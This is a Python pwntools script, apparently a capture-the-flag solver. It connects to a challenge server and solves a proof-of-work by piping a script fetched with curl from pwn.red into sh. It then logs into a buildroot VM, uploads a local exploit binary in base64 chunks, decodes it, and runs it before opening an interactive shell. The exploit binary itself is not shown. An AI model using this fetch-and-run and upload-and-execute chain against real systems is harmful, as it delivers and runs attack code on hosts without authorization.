#!/usr/bin/env python3
from pwn import *
import base64
import time
import subprocess
import re

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    match = re.search(r'curl -sSfL https://pwn.red/pow \| sh -s (.+)', challenge)
    if not match:
        return None
    pow_args = match.group(1)
    print(f"[*] Solving PoW...")
    result = subprocess.run(
        f"curl -sSfL https://pwn.red/pow | sh -s {pow_args}",
        shell=True, capture_output=True, timeout=120
    )
    return result.stdout.decode().strip()

def main():
    with open("solve_tiny", "rb") as f:
        data = f.read()
    b64 = base64.b64encode(data).decode()
    print(f"[*] Binary: {len(data)} bytes, b64: {len(b64)}")

    io = remote(HOST, PORT)
    data_recv = io.recvuntil(b"solution:", timeout=60).decode()
    sol = solve_pow(data_recv)
    if not sol:
        print("[-] PoW fail")
        return

    io.sendline(sol.encode())
    print("[*] Waiting boot...")
    io.recvuntil(b"buildroot login:", timeout=120)

    io.sendline(b"ctf")
    time.sleep(2)
    try: io.recv(timeout=1)
    except: pass

    print("[*] Uploading via cat heredoc...")
    io.sendline(b"rm -f /tmp/e.b64 /tmp/e")
    time.sleep(0.1)

    # Use cat with heredoc in smaller chunks
    io.sendline(b"cat > /tmp/e.b64 << 'ENDB64'")
    time.sleep(0.2)

    # Send in lines of ~200 chars to avoid issues
    line_size = 200
    for i in range(0, len(b64), line_size):
        chunk = b64[i:i+line_size]
        io.sendline(chunk.encode())
        time.sleep(0.01)
        if i % 20000 == 0:
            print(f"[*] {i}/{len(b64)} ({i*100//len(b64)}%)")

    io.sendline(b"ENDB64")
    time.sleep(2)

    print("[*] Verifying upload...")
    io.sendline(b"wc -c /tmp/e.b64")
    time.sleep(1)
    try:
        out = io.recvuntil(b"$", timeout=3)
        print(out.decode(errors='ignore'))
    except: pass

    print("[*] Decoding...")
    io.sendline(b"base64 -d /tmp/e.b64 > /tmp/e && chmod +x /tmp/e")
    time.sleep(1)

    io.sendline(b"ls -la /tmp/e")
    time.sleep(0.5)
    try:
        out = io.recvuntil(b"$", timeout=3)
        print(out.decode(errors='ignore'))
    except: pass

    print("[*] Running exploit...")
    io.sendline(b"/tmp/e")

    # Wait and collect all output
    time.sleep(5)
    io.interactive()

if __name__ == "__main__":
    main()
